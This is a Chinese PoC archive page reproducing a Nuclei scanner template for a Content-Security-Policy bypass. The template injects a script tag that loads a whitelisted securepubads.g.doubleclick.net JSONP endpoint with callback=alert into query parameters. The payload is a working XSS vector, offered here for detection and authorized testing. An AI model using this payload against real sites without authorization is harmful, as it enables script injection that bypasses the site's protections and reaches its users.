---
title: 'doubleclick-securepubads-csp-bypass: Content-Security-Policy Bypass - DoubleClick SecurePubAds'
cve: ''
severity: 中危
type: ''
vendor: ''
product: DoubleClick SecurePubAds
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/doubleclick-securepubads-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ZVeBuaMwfmSI22ihRY9zvIm5mcaGI9HXHoNrEKPK55mvueZM50543I15MGGHmHdVf5mgCh8Si7kthREq5yFSM3Ygs8OTi-jvH998_LNHcIblhW5BJP2Ihz8Q4RnccXX-7Nu06FM
references:
- https://s4e.io/tools/doubleclick-securepubads-content-security-policy-bypass-scanner
- https://support.google.com/admanager/thread/13035968/ads-failing-to-render-with-content-security-policy-violation?hl=en
- https://stackoverflow.com/questions/65004403/csp-content-security-policy-violation-stats-g-doubleclick-net-in-spite-of-host
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# doubleclick-securepubads-csp-bypass: Content-Security-Policy Bypass - DoubleClick SecurePubAds

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZVeBuaMwfmSI22ihRY9zvIm5mcaGI9HXHoNrEKPK55mvueZM50543I15MGGHmHdVf5mgCh8Si7kthREq5yFSM3Ygs8OTi-jvH998_LNHcIblhW5BJP2Ihz8Q4RnccXX-7Nu06FM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DoubleClick SecurePubAds
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: doubleclick-securepubads-csp-bypass

info:
  name: Content-Security-Policy Bypass - DoubleClick SecurePubAds
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,doubleclick-securepubads,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "doubleclick.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: doubleclick_securepubads_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://securepubads.g.doubleclick.net/gampad/ads?gdfp_req=1&output=json_html&iu=%2F32173961%2Fdesktop%2Ffrontpage%2Flisting&sz=300x250&url=https%3A%2F%2Fwww.reddit.com%2F&vrg=147&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "doubleclick_securepubads_csp_xss == true"
# digest: 490a0046304402201f945fd503663026af4ec7a35644b5068fe61c9ddef54675bd1f65ef5587d73c02205f6f4760a05dd5f58356f5a29b70fee058ef20821b7a648d4145c8110a52f18b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_doubleclick-securepubads-csp-bypass-content-security-policy-bypass-doubleclick-securepubad.yaml`](../../pocs/2025/2025_doubleclick-securepubads-csp-bypass-content-security-policy-bypass-doubleclick-securepubad.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/doubleclick-securepubads-csp-bypass.yaml
- https://s4e.io/tools/doubleclick-securepubads-content-security-policy-bypass-scanner
- https://support.google.com/admanager/thread/13035968/ads-failing-to-render-with-content-security-policy-violation?hl=en
- https://stackoverflow.com/questions/65004403/csp-content-security-policy-violation-stats-g-doubleclick-net-in-spite-of-host
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
